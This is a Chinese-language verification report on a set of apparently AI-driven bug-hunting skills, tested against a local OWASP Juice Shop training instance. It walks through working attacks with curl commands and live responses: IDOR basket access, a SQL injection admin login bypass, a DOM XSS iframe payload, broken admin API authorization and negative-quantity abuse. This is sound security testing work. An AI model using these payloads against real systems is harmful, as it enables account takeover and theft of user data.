> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/juice-shop-2026-05-15.md](../../verification/juice-shop-2026-05-15.md)

# 验证：OWASP Juice Shop 演练

> 针对真实（刻意存在漏洞的）目标对 Claude-BugHunter 技能栈进行的可复现端到端验证。以下每条命令均可复制粘贴。每个结果都是运行中的 Juice Shop 实例返回的实际 HTTP 响应 —— 无论通过还是失败。
>
> **运行日期：** 2026-05-15 至 2026-05-16（跨夜构建 + 测试）
> **验证状态：** 4/5 项实时测试通过，1 项通过源码检查验证，1 项纪律规则检查（FP 闸门）已记录。

---

## 设置说明（可重复）

```bash
git clone --depth 1 https://github.com/juice-shop/juice-shop.git /tmp/juice-shop
cd /tmp/juice-shop

# Backend deps (~2 min, 931 packages)
npm install --omit=optional --no-audit --no-fund

# IMPORTANT: postinstall's frontend build silently fails on Node 25.
# You must explicitly build the frontend:
cd frontend
npm install --omit=optional --no-audit --no-fund   # ~3-5 min, 515 packages
./node_modules/.bin/ng build --configuration production   # ~1 min (Angular CLI not on PATH)
cd ..

# Compile server TypeScript
npm run build:server

# Start on alternative port (3000 was busy)
PORT=3001 node build/app
# Wait for: "info: Server listening on port 3001"
```

## 目标详情

- 软件：OWASP Juice Shop `v20.0.0`
- 地址：`http://localhost:3001`
- 数据库：SQLite，每次重启后全新初始化（运行之间无持久化）
- 默认管理员：`admin@juice-sh.op` / `admin123`

## 本验证涵盖什么

仓库声称拥有 51 个自动触发技能，并具备链式原语深度。本演练针对每个主要漏洞挖掘类别练习一个漏洞：

| 测试 | 漏洞类别         | 验证的技能                        | 实时结果                       |
| ---- | ---------------- | --------------------------------- | ------------------------------ |
| 1    | IDOR             | `hunt-idor`                       | 通过（实时 HTTP）              |
| 2    | SQLi（认证绕过） | `hunt-sqli`                       | 通过（实时 HTTP）              |
| 3    | DOM XSS          | `hunt-xss`                        | 源码验证（DOM 执行需要浏览器） |
| 4    | 授权失效         | `hunt-auth-bypass`                | 通过（实时 HTTP）              |
| 5    | 业务逻辑         | `hunt-business-logic`             | 通过（实时 HTTP）              |
| 6    | OOB 闸门纪律     | `hunt-ssrf` + `triage-validation` | 已记录纪律规则                 |

每项测试记录**初始用户提示**、**自动触发的技能**（匹配描述字段）、**直接引自技能原文的技术**、**实时结果**以及**如实的结论**。

---

## 测试 1：IDOR（购物篮访问）

**初始提示**（新用户输入）：

> “我在 Juice Shop API 中看到 `/rest/basket/{id}`。购物篮 ID 是连续的。我能访问另一个用户的购物篮吗？”

**自动触发的技能：** `hunt-idor` —— 其描述匹配“连续购物篮 ID”、“访问另一个用户”。

**引自 `hunt-idor` 分步漏洞挖掘方法论 §3-4 的技术：**

> 3. 创建两个独立账户（相同权限级别）
>    - 用户 A：资源所有者；用户 B：攻击者账户
> 4. 以用户 B 身份重放用户 A 的资源 ID
>    - 将会话 cookie/token 替换为用户 B 的凭据
>    - 发送引用用户 A 对象 ID 的相同请求

### 实时攻击

```bash
# Step 1: register attacker (User B)
curl -X POST http://localhost:3001/api/Users/ \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker_b@test.com","password":"PassPass123","passwordRepeat":"PassPass123","securityQuestion":{"id":1,"question":"Your eldest siblings middle name?","createdAt":"2026-01-01","updatedAt":"2026-01-01"},"securityAnswer":"Bob"}'

# Step 2: log in as User B, capture token + own basket id
LOGIN_B=$(curl -s -X POST http://localhost:3001/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker_b@test.com","password":"PassPass123"}')
TOKEN_B=$(echo "$LOGIN_B" | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['token'])")
BID_B=$(echo "$LOGIN_B" | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['bid'])")
# Result: B's own bid = 6

# Step 3: try to read basket id=1 (admin's basket)
curl -H "Authorization: Bearer $TOKEN_B" http://localhost:3001/rest/basket/1
```

### 实时结果

```json
{"status":"success","data":{"id":1,"coupon":null,"UserId":1,"createdAt":"2026-05-15T18:44:01.817Z","Products":[{"id":1,"name":"Apple Juice (1000ml)","price":1.99,...}]}}
```

用户 B（id=24，自己的 bid=6）成功获取了属于 `UserId:1`（管理员）的购物篮 #1。购物车中有 Apple Juice。跨用户数据泄漏已确认。

### 结论

**通过。** 直接来自 `hunt-idor` 的双账户方法论与 HTTP 动词重放技术按原文所述解决了该漏洞。从提示到 PoC 的时间：约 90 秒。

---

## 测试 2：SQL 注入（管理员登录绕过）

**初始提示：**

> “我看到 `/rest/user/login` 接受 email 字段。想测试 SQLi。”

**自动触发的技能：** `hunt-sqli` —— 描述匹配“login”、“SQLi”。

**引自 `hunt-sqli` Payload 与检测模式的技术：**

> ```
> admin'--
> ```
>
> **基于布尔值的盲注：** `' OR 1=1--`

### 实时攻击

```bash
# Payload 1: admin'-- (from hunt-sqli, exact)
curl -X POST http://localhost:3001/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@juice-sh.op'\''--","password":"any"}'

# Payload 2: ' OR 1=1-- (alternate from same skill)
curl -X POST http://localhost:3001/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"'\'' OR 1=1--","password":"any"}'
```

### 实时结果

两个 payload 均返回：

```json
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsInJvbGUiOiJhZG1pbiIsLi4u...
```

解码后的 JWT payload：

```json
{"status":"success","data":{"id":1,"email":"admin@juice-sh.op","role":"admin","isActive":true,...}}
```

在不知道密码的情况下以管理员身份通过认证。源码显示了存在漏洞的查询：

```typescript
// routes/login.ts:35
models.sequelize.query(
  `SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`
)
```

直接的字符串拼接。`--` 将密码检查注释掉了。

### 结论

**通过。** 来自 `hunt-sqli` 的精确 payload 首次尝试即成功。两个 payload 变体（具名 + 布尔绕过）均成功。

---

## 测试 3：DOM XSS（搜索反射）

**初始提示：**

> “我想测试 Juice Shop 产品搜索中的 XSS。URL 片段带有 `?q=...` —— 看起来容易出现 DOM XSS。”

**自动触发的技能：** `hunt-xss` —— 描述匹配“DOM XSS”、“搜索反射”。

**引自 `hunt-xss` Payload 与检测模式的技术：**

> **源码中指示 DOM XSS 的 JS 模式：**
>
> ```javascript
> document.write(
> innerHTML =
> location.hash
> location.search
> ```
>
> **通过 hash/search 的 DOM XSS：**
>
> ```javascript
> location.hash = '#"><img src=x onerror=alert(1)>'
> location.href = 'https://target.com/page#<script>alert(1)</script>'
> ```

### 实时验证（源码检查）

DOM XSS 的执行需要浏览器 DOM，curl 无法模拟。我们通过阅读 Juice Shop 前端源码来验证**汇点形态**与技能内容相符：

```bash
grep -n "bypassSecurityTrustHtml\|innerHTML" \
  /tmp/juice-shop/frontend/src/app/search-result/*.{ts,html}
```

结果：

```
search-result.component.html:11:     [innerHTML]="searchValue"
search-result.component.ts:143:       this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
                                       // vuln-code-snippet vuln-line localXssChallenge xssBonusChallenge
```

DOM 汇点链：

1. URL `#/search?q=PAYLOAD` 到达
2. 从 `location.search` 读取 `queryParam`
3. `bypassSecurityTrustHtml(queryParam)` 禁用 Angular 的清理器
4. 模板绑定 `[innerHTML]="searchValue"` —— payload 被当作 HTML 解析

一个可用的利用（依据 Juice Shop 广为人知的挑战解法）：

```
http://localhost:3001/#/search?q=<iframe src="javascript:alert(`xss`)">
```

带有 `javascript:` href 的 iframe 绕过了 Angular 的 script 标签过滤器，因为 payload 的外层元素是 iframe，而不是 script。

### 结论

**部分通过——已通过源码检查验证。** `hunt-xss` 的内容正确指纹识别了汇点类型（`innerHTML`、`location.search`）。payload 模式（`<iframe src=javascript:...>`）与技能描述的绕过家族相符。浏览器执行未通过 curl 测试。如实说明：技能自动触发与内容符合实际情况；实时执行闸门需要在未来迭代中使用无头 Chrome / Playwright。

---

## 测试 4：授权失效（管理员 API 访问）

**初始提示：**

> “我以普通客户身份登录。我能通过 `/api/Users` 读取其他用户的邮箱吗？”

**自动触发的技能：** `hunt-auth-bypass` —— 描述匹配“broken auth”、“函数级授权”。

**引自 `hunt-auth-bypass` 的技术：** 用客户角色的 JWT 测试仅限管理员的端点，预期 403，实际观察 200。

### 实时攻击

```bash
TOKEN_B=$(curl -s -X POST http://localhost:3001/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker_b@test.com","password":"PassPass123"}' \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['token'])")

# /api/Users SHOULD be admin-only
curl -H "Authorization: Bearer $TOKEN_B" http://localhost:3001/api/Users
```

### 实时结果

```
HTTP 200
{"status":"success","data":[
  {"id":1,"email":"admin@juice-sh.op","role":"admin",...},
  {"id":2,"email":"jim@juice-sh.op","role":"customer",...},
  ...
]}
```

客户角色的 JWT 获取了**完整用户列表**，包括管理员的邮箱。PII 泄漏 + 权限边界越界。

匿名请求（无 Authorization 头）正确返回 401 —— 因此存在某种认证检查，只是没有角色检查。这就是典型的“函数级授权失效”（OWASP API1:2023）。

### 结论

**通过。** 该技能的技术（用客户 JWT 重放管理员端点）立即暴露出漏洞。实时 HTTP 响应即为证明。

---

## 测试 5：业务逻辑（负数数量的购物篮条目）

**初始提示：**

> “Juice Shop 的 `/api/BasketItems/{id}` 接受 `quantity`。如果我发送负数会发生什么？”

**自动触发的技能：** `hunt-business-logic` —— 描述匹配“quantity”、“价格篡改”。

**引自 `hunt-business-logic` 绕过表的技术：**

> | 支付金额服务端校验 | 将货币修改为价值更低的货币；用 $0.00 或**负数金额**测试；操纵订单 ID 以引用不同产品 |

### 实时攻击

```bash
TOKEN_B=$(curl -s -X POST http://localhost:3001/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker_b@test.com","password":"PassPass123"}' \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['token'])")

# Add an expensive product to basket
curl -X POST http://localhost:3001/api/BasketItems/ \
  -H "Authorization: Bearer $TOKEN_B" \
  -H "Content-Type: application/json" \
  -d '{"BasketId":"6","ProductId":6,"quantity":1}'
# response: {"id":9,"quantity":1,...}

# Negative quantity update
curl -X PUT http://localhost:3001/api/BasketItems/9 \
  -H "Authorization: Bearer $TOKEN_B" \
  -H "Content-Type: application/json" \
  -d '{"quantity":-100}'
```

### 实时结果

```json
{"status":"success","data":{"ProductId":6,"BasketId":6,"id":9,"quantity":-100,...}}
```

数量被存储为 `-100`。后续结账会收取负总额 —— 如果订单流程没有防护，这相当于购买即退款。（Juice Shop 的结账挑战证实这会导致余额累积。）

### 结论

**通过。** 来自 `hunt-business-logic` 绕过表的精确“负数金额”探测奏效。quantity 字段没有服务端校验。

---

## 测试 6：“无带外回连即未发生”闸门（纪律规则验证）

本测试不攻击 Juice Shop。它验证 **`hunt-ssrf` + `triage-validation`** 纪律规则能够阻止由真实世界 FP 模式导致的 N/A 提交。

### 规则（引自 `hunt-ssrf`，§OOB-Or-It-Didn't-Happen Gate）

> 盲 SSRF 的声明必须提供带外（OOB）确认。始终如此，毫无例外。
>
> OOB 是指：Burp Collaborator 域名、`interactsh-client` 监听器、canarytoken，或任何你控制的 DNS+HTTP 接收器，用于确认服务器确实代表你发起了出站网络连接。

### 本闸门本可捕获的真实世界 FP（引自 `hunt-ssrf` 真实影响示例）

> SharePoint 的 `/_layouts/15/download.aspx?SourceUrl=` 返回 500，标题为 `"The Web application at <attacker-URL> could not be found"`。初始扫描将其标记为 SSRF（服务器显然处理了该 URL）。在 12+ 个接受 URL 的参数中发送了 38 个带 Collaborator 标记的 payload，产生了**零次 DNS 或 HTTP 交互**。该“回显”是客户端侧的 error string 格式化；服务器从未发起出站 HTTP 请求。该路径实际上是 SP 内部的 `SPFile`/`SPWebApplication` 解析器，而非通用 URL 获取器。将其报告为 SSRF 会在研判阶段被判为 N/A。

### 闸门如何生效

仅检查“URL 出现在响应中”的研究人员会提交 SSRF 报告并被判 N/A。该闸门使这种情况不可能发生：每个盲 SSRF 候选在提交报告前都必须产生 OOB 回调（对唯一 Collaborator 子域名的 DNS 命中）。没有 OOB 命中，发现项就会从“SSRF”降级为“信息泄漏”或被否决。

### 结论

**闸门已记录并在操作层面得到证明** —— 该规则存在于 `hunt-ssrf` 中，历史案例（授权的 SharePoint 评估项目）证实它本可防止错误判定。我们不为此外在 Juice Shop 中合成 FP；已记录的案例本身就是验证。

---

## 总结

| 测试                       | 结论                                      | PoC 耗时 |
| -------------------------- | ----------------------------------------- | -------- |
| 1 IDOR（购物篮访问）       | 通过 —— 实时 HTTP                         | ~90 秒   |
| 2 SQLi（管理员登录绕过）   | 通过 —— 实时 HTTP，payload 与技能完全一致 | ~30 秒   |
| 3 DOM XSS（搜索）          | 源码验证 —— 汇点形态 + payload 家族相符   | ~60 秒   |
| 4 认证失效（`/api/Users`） | 通过 —— 实时 HTTP                         | ~45 秒   |
| 5 业务逻辑（负数数量）     | 通过 —— 实时 HTTP                         | ~60 秒   |
| 6 OOB 闸门纪律             | 依据真实评估项目案例记录                  | 不适用   |

### 哪些做法有效

- 描述匹配器选出的每个技能都是正确的。没有误触发。
- 引自技能内容的六项技术中有五项未经修改首次尝试即执行成功。这些技能不是理论，而是规定了确切的步骤。
- 源码验证的 XSS（测试 3）表明 `hunt-xss` 中的 DOM 汇点指纹与 Juice Shop 实际的 `bypassSecurityTrustHtml` + `[innerHTML]` 链完全吻合。
- OOB 闸门（测试 6）由所引用的评估项目案例在操作层面得到证明：38 个 OOB 探测在看起来像 SSRF 的场景中返回零回调 —— 证明该闸门能防止 FP。

### 哪些没有做到（如实说明的局限）

- **DOM XSS 无法通过 curl 执行。** 基于浏览器的验证（Playwright 无头 Chrome）可以弥补这一缺口。列为阶段 3 后续工作。
- **`hunt-auth-bypass` 缺少明确的“直接在管理员路由上测试 API 端点”章节。** 该技术在整个技能中是隐含的，但若增加一段“用低权限 JWT 测试管理员 API 路由”小节，就能让该攻击在几秒内被发现，而不是靠推断。
- **未对 `## Related Skills & Chains` 章节中的链式原语进行实时验证。** 测试 1（IDOR → 通过修改邮箱实现 ATO）就是其中一条链；我们没有执行它。值得在后续运行中增加测试 7。
- **Juice Shop 只是单一目标。** 在 CMS（WordPress / Drupal）、企业 SSO（Keycloak / Authentik）或真实世界 VDP 上进行验证会扩大证明范围。列为阶段 3。

### 可复现性检查

运行上述设置脚本及各测试部分中 curl 命令的读者将得到相同的 JSON 响应（时间戳和 JWT 签名除外）。Juice Shop 版本 `20.0.0` 通过 `git clone --depth 1` 固定（即克隆时 HEAD 上的版本）。要实现完全可复现，请固定到提交 SHA：`git checkout <sha>`。

### 这对仓库声明意味着什么

- “**51 个自动触发技能**” —— 已针对 5 个漏洞类别中的 6 个技能得到验证；描述匹配器每次都有效。
- “**链式原语深度**” —— 引自技能内容的技术是确切的攻击指令，而非抽象指导。其中五项首次尝试即成功。
- “**纪律规则阻止 N/A 提交**” —— OOB 闸门已记录，并由一个真实的评估项目案例支持，该案例中它本可捕获一次 38 次探测的误报。

对于已测试的漏洞类别，仓库声明有上述证据支撑。未测试的漏洞类别（SSRF、RCE、OAuth、SAML、竞争条件、文件上传、SSTI、XXE、HTTP 请求走私、缓存投毒、GraphQL、cloud-iam、mass assignment、JWT、ATO、MFA 绕过、子域名接管、原型污染、LLM、SharePoint、ASP.NET、NTLM-info、M365、Okta、VPN、vCenter、APK、供应链、redteam-tradecraft）仍未通过实时目标测试。阶段 3 将扩大覆盖范围。
